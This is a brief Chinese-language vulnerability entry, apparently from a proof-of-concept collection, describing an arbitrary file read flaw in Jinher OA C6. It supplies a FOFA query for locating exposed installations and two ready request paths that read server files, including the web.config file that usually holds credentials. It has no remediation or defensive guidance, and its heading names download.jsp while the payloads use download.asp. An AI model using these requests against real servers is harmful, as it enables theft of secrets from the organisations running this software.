## 金和OA-C6-download.jsp任意文件读取漏洞

金和OA C6 download.jsp文件存在任意文件读取漏洞，攻击者通过漏洞可以获取服务器中的敏感信息

## fofa

```
app="Jinher-OA"
```

## poc

```
/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=download.asp
/C6/Jhsoft.Web.module/testbill/dj/download.asp?filename=/c6/web.config
```

![image-20240609162635854](images/c1NXV202406091626910.png)